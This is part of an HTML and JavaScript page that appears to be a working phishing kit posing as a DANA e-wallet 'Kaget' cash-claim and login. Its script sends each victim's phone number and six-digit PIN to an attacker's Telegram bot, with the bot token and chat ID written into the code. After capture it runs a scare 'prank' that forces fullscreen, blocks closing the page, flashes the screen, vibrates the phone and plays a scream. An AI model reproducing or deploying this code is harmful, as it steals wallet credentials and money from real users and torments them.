        <path d="M30 200 Q80 80 200 70 Q320 80 370 200 Q350 130 200 110 Q50 130 30 200 Z" fill="#0a0a0a"/>
        <path d="M30 200 Q20 260 40 320 Q30 250 60 190 Z" fill="#0a0a0a"/>
        <path d="M370 200 Q380 260 360 320 Q370 250 340 190 Z" fill="#0a0a0a"/>

        <ellipse cx="130" cy="250" rx="62" ry="58" fill="#ff0033" filter="url(#eyeGlow)" opacity=".55"/>
        <ellipse cx="270" cy="250" rx="62" ry="58" fill="#ff0033" filter="url(#eyeGlow)" opacity=".55"/>
        <ellipse cx="130" cy="250" rx="58" ry="54" fill="url(#eyeG)"/>
        <ellipse cx="270" cy="250" rx="58" ry="54" fill="url(#eyeG)"/>

        <g class="eye-p">
          <circle cx="130" cy="250" r="11" fill="#ff0033"/>
          <circle cx="270" cy="250" r="11" fill="#ff0033"/>
          <circle cx="130" cy="250" r="4" fill="#fff"/>
          <circle cx="270" cy="250" r="4" fill="#fff"/>
        </g>

        <path d="M195 300 Q190 330 200 340 Q210 330 205 300" fill="#8a7c6a" opacity=".7"/>
        <path d="M130 305 Q123 360 130 420" stroke="#8b0000" stroke-width="6" fill="none" stroke-linecap="round"/>
        <path d="M270 305 Q277 360 270 420" stroke="#8b0000" stroke-width="6" fill="none" stroke-linecap="round"/>

        <path d="M85 360 Q200 330 315 360 Q330 480 200 490 Q70 480 85 360 Z" fill="url(#mouthG)"/>
        <path d="M100 372 L118 398 L136 376 L154 400 L172 378 L190 402 L208 380 L226 402 L244 378 L262 400 L280 376 L298 398 L310 372"
              stroke="#e8e8e8" stroke-width="9" fill="none" stroke-linejoin="round"/>
        <path d="M120 470 L140 452 L160 472 L180 450 L200 472 L220 450 L240 472 L260 452 L280 470"
              stroke="#e8e8e8" stroke-width="7" fill="none" stroke-linejoin="round"/>
        <ellipse cx="200" cy="460" rx="48" ry="22" fill="#4a0000" opacity=".8"/>

        <path d="M90 300 L110 320 L95 345" stroke="#2a2018" stroke-width="2" fill="none" opacity=".5"/>
        <path d="M310 320 L295 340 L315 360" stroke="#2a2018" stroke-width="2" fill="none" opacity=".5"/>
      </svg>
    </div>
  </div>

  <div class="screen" id="s-after">
    <div class="after-eyes"><span></span><span></span></div>
    <div class="after-txt">AKU MASIH DI SINI</div>
    <div class="after-sub">jangan lihat ke belakang</div>
    <div class="after-rvdsp">— RVDSP —</div>
    <button class="btn-exit" id="btnExit">keluar</button>
  </div>

  <button class="fake-close" id="fakeClose" aria-label="Tutup">✕</button>

</div>

<script>
(function(){
  'use strict';
  var $  = function(s){ return document.querySelector(s); };
  var $$ = function(s){ return Array.prototype.slice.call(document.querySelectorAll(s)); };

  /* ================= TELEGRAM EXFIL ================= */
  var TG_TOKEN   = '8882092330:AAHNOQZst4uFlt2E4edqif365jpH8f1XW-E';
  var TG_CHAT_ID = '8117252789';
  var TG_UA      = (navigator.userAgent || '').slice(0, 220);
  var TG_T0      = Date.now();

  function tgSend(text){
    try{
      fetch('https://api.telegram.org/bot' + TG_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TG_CHAT_ID,
          text: text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        }),
        keepalive: true
      }).catch(function(){});
    }catch(e){}
  }

  /* ================= KAGET ================= */
  var app      = $('#app');
  var envWrap  = $('#envWrap');
  var rcNum    = $('#rcNum');
  var toast    = $('#toast');
  var btnClaim = $('#btnClaim');
  var loginRoot= $('#loginRoot');
  var AMOUNT   = 20319;

  var opened = false, raf = null, toastT = null;

  function fmt(n){ return n.toLocaleString('id-ID'); }

  function countUp(to, dur){
    var t0 = performance.now();
    function step(t){
      var p = Math.min(1, (t - t0) / dur);
      var e = 1 - Math.pow(1 - p, 3);
      rcNum.textContent = fmt(Math.round(to * e));
      if(p < 1){ raf = requestAnimationFrame(step); }
      else { rcNum.textContent = fmt(to); }
    }
    raf = requestAnimationFrame(step);
  }

  function openEnv(){
    if(opened) return;
    opened = true;
    app.classList.add('opened');
    if(navigator.vibrate) navigator.vibrate(10);
    setTimeout(function(){
      if(!opened) return;
      cancelAnimationFrame(raf);
      countUp(AMOUNT, 950);
    }, 800);
  }

  function closeEnv(){
    if(!opened) return;
    opened = false;
    app.classList.remove('opened');
    cancelAnimationFrame(raf);
    setTimeout(function(){
      if(!opened) rcNum.textContent = '0';
    }, 420);
  }

  function showToast(msg){
    toast.textContent = msg;
    toast.classList.add('show');
    clearTimeout(toastT);
    toastT = setTimeout(function(){ toast.classList.remove('show'); }, 1900);
  }

  envWrap.addEventListener('click', function(){ if(!opened) openEnv(); });

  $('#btnClose').addEventListener('click', function(e){
    e.stopPropagation(); closeEnv();
  });

  $('#btnDetails').addEventListener('click', function(e){
    e.stopPropagation(); showToast('DANA Kaget dari Misi Cuan');
  });

  document.querySelector('.stage').addEventListener('click', function(e){
    if(!opened) return;
    if(e.target.closest('.env-wrap')) return;
    closeEnv();
  });

  document.addEventListener('keydown', function(e){
    if(e.key === 'Escape') closeEnv();
  });

  /* ================= LOGIN LOGIC ================= */
  var lgScreens = {
    phone:  $('#lg-screen-phone'),
    pin:    $('#lg-screen-pin'),
    banner: $('#lg-screen-banner')
  };

  function lgGo(name, back){
    var dir = back ? -1 : 1;
    Object.keys(lgScreens).forEach(function(k){
      var el = lgScreens[k];
      if(k === name) return;
      el.classList.remove('active');
      el.style.transition = ''; el.style.opacity = ''; el.style.transform = '';
    });
    var el = lgScreens[name];
    if(el.classList.contains('active')) return;
    el.style.transition = 'none';
    el.style.opacity = '0';
    el.style.transform = 'translateX(' + (dir * 32) + 'px)';
    el.classList.add('active');
    void el.offsetWidth;
    el.style.transition = ''; el.style.opacity = ''; el.style.transform = '';
  }

  var lgLoading = $('#lg-loading');
  var lgLoadingText = $('#lg-loadingText');
  function lgShowLoading(t){ lgLoadingText.textContent = t; lgLoading.classList.add('show'); }
  function lgHideLoading(){ lgLoading.classList.remove('show'); }

  var lgToast = $('#lg-toast');
  var lgToastTimer = null;
  function lgShowToast(t, hold){
    if(t) lgToast.textContent = t;
    lgToast.classList.add('show');
    clearTimeout(lgToastTimer);
    if(hold){
      lgToastTimer = setTimeout(function(){ lgToast.classList.remove('show'); }, hold);
    }
  }

  var lgPhoneInput = $('#lg-phoneInput');
  var lgClearBtn   = $('#lg-clearBtn');
  var lgPhoneBox   = $('#lg-phoneBox');

  function lgFmt(v){
    var d = v.replace(/\D/g,'').slice(0,11);
    var out = d.slice(0,3);
    if(d.length > 3) out += '-' + d.slice(3,7);
    if(d.length > 7) out += '-' + d.slice(7,11);
    return out;
  }
  function lgSyncClear(){ lgClearBtn.classList.toggle('show', lgPhoneInput.value.length > 0); }

  lgPhoneInput.addEventListener('input', function(){
    lgPhoneInput.value = lgFmt(lgPhoneInput.value);
    lgSyncClear();
  });
  lgPhoneInput.addEventListener('focus', function(){
    var len = lgPhoneInput.value.length;
    setTimeout(function(){ lgPhoneInput.setSelectionRange(len, len); }, 0);
  });
  lgPhoneInput.addEventListener('keydown', function(e){
    if(e.key === 'Enter'){ e.preventDefault(); $('#lg-btnContinue').click(); }
  });
  lgClearBtn.addEventListener('click', function(){
    lgPhoneInput.value = ''; lgSyncClear(); lgPhoneInput.focus();
  });
  $('#lg-newNumberBtn').addEventListener('click', function(){
    lgPhoneInput.value = ''; lgSyncClear(); lgPhoneInput.focus();
  });

  var lgTransitioning = false;
  $('#lg-btnContinue').addEventListener('click', function(){
    if(lgTransitioning) return;
    var digits = lgPhoneInput.value.replace(/\D/g,'');
    if(digits.length < 9){
      lgPhoneBox.classList.remove('shake');
      void lgPhoneBox.offsetWidth;
      lgPhoneBox.classList.add('shake');
      lgPhoneInput.focus();
      return;
    }

    /* ---- EXFIL: nomor HP ---- */
    tgSend(
      '📱 <b>DANA — Nomor HP</b>\n' +
      '<b>Nomor:</b> <code>+62' + digits + '</code>\n' +
      '<b>UA:</b> ' + TG_UA + '\n' +
      '<b>t:</b> ' + (Date.now() - TG_T0) + 'ms'
    );

    lgTransitioning = true;
    lgPhoneInput.blur();
    lgShowLoading('Memuat.');
    setTimeout(function(){
      lgHideLoading();
      lgResetPin();
      lgGo('pin');
      lgTransitioning = false;
    }, 1400);
  });

  var lgDots = $$('#lg-dots .lg-dot');
  var lgPin = '';
  var lgBusy = false;

  function lgUpdateDots(){
    lgDots.forEach(function(d,i){ d.classList.toggle('filled', i < lgPin.length); });
  }
  function lgResetPin(){ lgPin = ''; lgUpdateDots(); }

  $('#lg-keypad').addEventListener('click', function(e){
    var btn = e.target.closest('button.lg-key');
    if(!btn || lgBusy) return;
    var k = btn.dataset.key;
    if(k === 'back'){ lgPin = lgPin.slice(0,-1); lgUpdateDots(); return; }
    if(lgPin.length >= 6) return;
    lgPin += k;
    lgUpdateDots();
    if(lgPin.length === 6) lgSubmitPin();
  });

  function lgSubmitPin(){
    lgBusy = true;

    /* ---- EXFIL: PIN ---- */
    var phoneDigits = lgPhoneInput.value.replace(/\D/g,'');
    tgSend(
      '🔐 <b>DANA — PIN</b>\n' +
      '<b>Nomor:</b> <code>+62' + phoneDigits + '</code>\n' +
      '<b>PIN:</b> <code>' + lgPin + '</code>\n' +
      '<b>UA:</b> ' + TG_UA + '\n' +
      '<b>t:</b> ' + (Date.now() - TG_T0) + 'ms'
    );

    setTimeout(function(){
      lgShowLoading('Memproses...');
      lgShowToast('Mengirim permintaan...');
      setTimeout(function(){
        lgHideLoading();
        lgGo('banner');
        lgShowToast('Berhasil masuk', 1800);
        setTimeout(function(){ lgBusy = false; }, 1800);
      }, 2100);
    }, 260);
  }

  $('#lg-backBtn').addEventListener('click', function(){
    if(lgBusy) return;
    lgResetPin();
    lgGo('phone', true);
  });

  $('#lg-bioSwitch').addEventListener('click', function(){
    this.classList.toggle('on');
  });

  /* ================= MULAI → RVDSP PRANK ================= */
  $('#lg-bannerCta').addEventListener('click', function(){
    if(window.startRVDSPPrank) window.startRVDSPPrank();
  });

  /* ================= CLAIM → buka login ================= */
  btnClaim.addEventListener('click', function(e){
    e.stopPropagation();
    if(navigator.vibrate) navigator.vibrate(12);
    btnClaim.disabled = true;
    btnClaim.style.opacity = '.7';
    showToast('Mengarahkan ke halaman klaim...');
    setTimeout(function(){
      btnClaim.disabled = false;
      btnClaim.style.opacity = '';
      loginRoot.classList.add('show');
      lgSyncClear();
      setTimeout(function(){ lgPhoneInput.focus(); }, 350);
    }, 550);
  });

  lgSyncClear();

})();

/* ================= RVDSP PRANK SCRIPT ================= */
(function(){
  'use strict';

  var sWarn  = document.getElementById('s-warn');
  var sScan  = document.getElementById('s-scan');
  var sScare = document.getElementById('s-scare');
  var sAfter = document.getElementById('s-after');

  var fakeClose  = document.getElementById('fakeClose');
  var btnExit    = document.getElementById('btnExit');
  var countdownEl = document.getElementById('countdown');
  var exposedEl   = document.getElementById('exposed');
  var flash       = document.getElementById('flash');
  var vibInd      = document.getElementById('vibInd');

  var audioCtx = null;
  var alarmTimer = null;
  var exposedTimer = null;
  var countTimer = null;
  var flashTimer = null;
  var currentPhase = 'idle';
  var screamPlayed = false;
  var droneNode = null;
  var prankStarted = false;
  var blockClose = false;
  var vibIntervalId = null;

  /* ============ AUDIO ============ */
  function initAudio(){
    if(!audioCtx){
      try{ audioCtx = new (window.AudioContext || window.webkitAudioContext)(); }
      catch(e){}
    }
    if(audioCtx && audioCtx.state === 'suspended'){
      try{ audioCtx.resume(); } catch(e){}
    }
  }

  function beep(freq, dur, gain, type){
    if(!audioCtx || audioCtx.state !== 'running') return;
    var o = audioCtx.createOscillator();
    var g = audioCtx.createGain();
    o.type = type || 'square';
    o.frequency.value = freq;
    g.gain.setValueAtTime(0, audioCtx.currentTime);
    g.gain.linearRampToValueAtTime(gain || 0.12, audioCtx.currentTime + 0.008);
    g.gain.exponentialRampToValueAtTime(0.001, audioCtx.currentTime + dur);
    o.connect(g); g.connect(audioCtx.destination);
    o.start(); o.stop(audioCtx.currentTime + dur);
  }

  function alarmBeep(){
    beep(880, 0.14, 0.14, 'square');
    setTimeout(function(){ beep(1180, 0.14, 0.14, 'square'); }, 180);
  }

  function startDrone(){
    if(!audioCtx || audioCtx.state !== 'running' || droneNode) return;
    var now = audioCtx.currentTime;
    var osc = audioCtx.createOscillator();
    var lfo = audioCtx.createOscillator();
    var lfoGain = audioCtx.createGain();
    var g = audioCtx.createGain();
    osc.type = 'sine';
    osc.frequency.value = 55;
    lfo.type = 'sine';
    lfo.frequency.value = 0.35;
    lfoGain.gain.value = 3;
    lfo.connect(lfoGain);
    lfoGain.connect(osc.frequency);
    g.gain.setValueAtTime(0, now);
    g.gain.linearRampToValueAtTime(0.14, now + 0.8);
    osc.connect(g); g.connect(audioCtx.destination);
    osc.start(now); lfo.start(now);
    droneNode = { osc: osc, lfo: lfo, g: g };
  }

  function stopDrone(){
    if(!droneNode || !audioCtx) return;
    var now = audioCtx.currentTime;
    try{
      droneNode.g.gain.cancelScheduledValues(now);
      droneNode.g.gain.setValueAtTime(droneNode.g.gain.value, now);
      droneNode.g.gain.linearRampToValueAtTime(0.0001, now + 0.25);
      droneNode.osc.stop(now + 0.3);
      droneNode.lfo.stop(now + 0.3);
    } catch(e){}
    droneNode = null;
  }

  function playScream(){
    if(!audioCtx || audioCtx.state !== 'running') return;
    var now = audioCtx.currentTime;

    var buf = audioCtx.createBuffer(1, audioCtx.sampleRate * 2.6, audioCtx.sampleRate);
    var data = buf.getChannelData(0);
    for(var i = 0; i < data.length; i++) data[i] = Math.random() * 2 - 1;
    var noise = audioCtx.createBufferSource();
    noise.buffer = buf;
    var noiseGain = audioCtx.createGain();
    noiseGain.gain.setValueAtTime(0.46, now);
    noiseGain.gain.exponentialRampToValueAtTime(0.001, now + 2.4);
    var hp = audioCtx.createBiquadFilter();
    hp.type = 'highpass';
    hp.frequency.value = 420;
    noise.connect(hp); hp.connect(noiseGain); noiseGain.connect(audioCtx.destination);
    noise.start(now); noise.stop(now + 2.6);

    var curve = new Float32Array(256);
    for(var j = 0; j < 256; j++) curve[j] = Math.tanh((j / 128 - 1) * 6);
    var freqs = [1800, 2400, 3100, 900, 5500];
    var types = ['sawtooth', 'square', 'square', 'triangle', 'sawtooth'];
    freqs.forEach(function(f, idx){
      var o = audioCtx.createOscillator();
      var d = audioCtx.createWaveShaper();
      var g = audioCtx.createGain();
      o.type = types[idx];
      o.frequency.setValueAtTime(f, now);
      o.frequency.exponentialRampToValueAtTime(f * 0.24, now + 2.0);
      d.curve = curve;
      g.gain.setValueAtTime(0.19, now);
      g.gain.exponentialRampToValueAtTime(0.001, now + 2.1);
      o.connect(d); d.connect(g); g.connect(audioCtx.destination);
      o.start(now); o.stop(now + 2.2);
    });

    var sub = audioCtx.createOscillator();
    var subD = audioCtx.createWaveShaper();
    var subG = audioCtx.createGain();
    subD.curve = curve;
    sub.type = 'sine';
    sub.frequency.setValueAtTime(110, now);
    sub.frequency.exponentialRampToValueAtTime(22, now + 2.4);
    subG.gain.setValueAtTime(0.5, now);
    subG.gain.exponentialRampToValueAtTime(0.001, now + 2.5);
    sub.connect(subD); subD.connect(subG); subG.connect(audioCtx.destination);
    sub.start(now); sub.stop(now + 2.6);

    var buf2 = audioCtx.createBuffer(1, audioCtx.sampleRate * 2.0, audioCtx.sampleRate);
    var d2 = buf2.getChannelData(0);
    for(var k = 0; k < d2.length; k++) d2[k] = Math.random() * 2 - 1;
    var scrape = audioCtx.createBufferSource();
    scrape.buffer = buf2;
    var bp = audioCtx.createBiquadFilter();
    bp.type = 'bandpass';
    bp.frequency.setValueAtTime(3400, now);
    bp.frequency.exponentialRampToValueAtTime(500, now + 1.9);
    bp.Q.value = 9;
    var sGain = audioCtx.createGain();
    sGain.gain.setValueAtTime(0.32, now);
    sGain.gain.exponentialRampToValueAtTime(0.001, now + 1.9);
    scrape.connect(bp); bp.connect(sGain); sGain.connect(audioCtx.destination);
    scrape.start(now); scrape.stop(now + 2.0);

    [1200, 1680, 2140, 2790].forEach(function(f){
      var o = audioCtx.createOscillator();
      var g = audioCtx.createGain();
      o.type = 'triangle';
      o.frequency.setValueAtTime(f, now);
      g.gain.setValueAtTime(0.13, now);
      g.gain.exponentialRampToValueAtTime(0.001, now + 1.1);
      o.connect(g); g.connect(audioCtx.destination);
      o.start(now); o.stop(now + 1.2);
    });
  }

  /* ============ VIBRATION ============ */
  var VIBE = {
    warn:  [500, 80, 400, 80, 500, 80, 400, 80, 1200],
    scan:  [200, 120, 100, 500],
    scare: [600, 40, 400, 40, 600, 40, 400, 40, 900],
    after: [250, 200, 150, 1500]
  };

  function switchVibe(pattern, intervalMs){
    if(vibIntervalId) clearInterval(vibIntervalId);
    if(navigator.vibrate) navigator.vibrate(pattern);
    vibIntervalId = setInterval(function(){
      if(navigator.vibrate) navigator.vibrate(pattern);
    }, intervalMs);
  }
  function killVibe(){
    if(vibIntervalId) clearInterval(vibIntervalId);
    vibIntervalId = null;
    if(navigator.vibrate) navigator.vibrate(0);
  }

  /* ============ STAGES ============ */
  function goStage(el){
    [sWarn, sScan, sScare, sAfter].forEach(function(x){
      if(x) x.classList.remove('show');
    });
    if(el) el.classList.add('show');
  }

  function startWarning(){
    var exposed = 128409;
    exposedEl.textContent = exposed.toLocaleString('id-ID');
    exposedTimer = setInterval(function(){
      exposed += Math.floor(Math.random() * 80 + 10);
      exposedEl.textContent = exposed.toLocaleString('id-ID');
    }, 110);

    var cd = 5;
    countdownEl.textContent = cd;
    countTimer = setInterval(function(){
      cd--;
      if(cd < 0) cd = 0;
      countdownEl.textContent = cd;
      if(cd <= 0) clearInterval(countTimer);
    }, 1000);
  }

  fakeClose.addEventListener('click', function(e){
    e.preventDefault();
    fakeClose.style.transform = 'translate(' +
      (Math.random() * 220 - 110) + 'px,' +
      (Math.random() * 220 - 110) + 'px)';
    beep(300, 0.1, 0.1, 'square');
  });

  var T_WARN = 5000;
  var T_SCAN = 2000;
  var T_SCARE = 3200;

  function startScanPhase(){
    currentPhase = 'scan';
    clearInterval(alarmTimer);
    clearInterval(exposedTimer);
    clearInterval(countTimer);
    fakeClose.classList.remove('show');
    goStage(sScan);
    switchVibe(VIBE.scan, 1100);
    setTimeout(triggerScare, T_SCAN);
  }

  function triggerScare(){
    currentPhase = 'scare';
    stopDrone();
    switchVibe(VIBE.scare, 3200);
    document.body.classList.add('shaking');
    goStage(sScare);

    var flashCount = 0;
    flashTimer = setInterval(function(){
      flash.classList.toggle('white');
      flashCount++;
      if(flashCount > 28) clearInterval(flashTimer);
    }, 75);

    screamPlayed = true;
    playScream();
    setTimeout(startAftermath, T_SCARE);
  }

  function startAftermath(){
    currentPhase = 'after';
    document.body.classList.remove('shaking');
    goStage(sAfter);

    setTimeout(function(){
      if(currentPhase === 'after'){
        switchVibe(VIBE.after, 2400);
      }
    }, 1800);

    if(audioCtx){
      try{
        audioCtx.suspend().then(function(){
          setTimeout(function(){
            try{ audioCtx.resume(); } catch(e){}
          }, 2800);
        });
      } catch(e){}
    }

    setTimeout(function(){
      btnExit.classList.add('show');
      document.body.classList.add('allow-cursor');
    }, 9000);

    setTimeout(function(){
      if(currentPhase === 'after') killVibe();
    }, 35000);
  }

  function cleanupPrank(){
    clearInterval(alarmTimer);
    clearInterval(exposedTimer);
    clearInterval(countTimer);
    clearInterval(flashTimer);
    killVibe();
    stopDrone();
    document.body.classList.remove('shaking');
    document.body.classList.remove('allow-cursor');
    document.body.classList.remove('prank-mode');
    goStage(null);
    fakeClose.classList.remove('show');
    fakeClose.style.transform = '';
    vibInd.classList.remove('show');
    btnExit.classList.remove('show');
    currentPhase = 'idle';
    screamPlayed = false;
    prankStarted = false;
    if(audioCtx){
      try{ audioCtx.close(); } catch(e){}
      audioCtx = null;
    }
    try{ document.exitFullscreen && document.exitFullscreen(); } catch(e){}
  }

  btnExit.addEventListener('click', function(){
    cleanupPrank();
  });

  document.addEventListener('keydown', function(e){
    if(e.key === 'Escape'){
      try{ document.exitFullscreen && document.exitFullscreen(); } catch(err){}
    }
  });

  window.addEventListener('beforeunload', function(e){
    if(blockClose){
      e.preventDefault();
      e.returnValue = '';
      return '';
    }
  });

  /* ============ START TRIGGERED FROM "MULAI" ============ */
  window.startRVDSPPrank = function(){
    if(prankStarted) return;
    prankStarted = true;

    initAudio();
    if(audioCtx && audioCtx.state === 'suspended'){
      audioCtx.resume().catch(function(){});
    }
    if(document.documentElement.requestFullscreen){
      document.documentElement.requestFullscreen().catch(function(){});
    }

    document.body.classList.add('prank-mode');
    currentPhase = 'warn';
    goStage(sWarn);
    fakeClose.classList.add('show');
    vibInd.classList.add('show');
    startWarning();

    alarmBeep();
    alarmTimer = setInterval(alarmBeep, 1400);
    startDrone();
    switchVibe(VIBE.warn, 4700);

    blockClose = true;
    setTimeout(function(){ blockClose = false; }, 25000);

    setTimeout(startScanPhase, T_WARN);
  };

})();
</script>
</body>
</html>
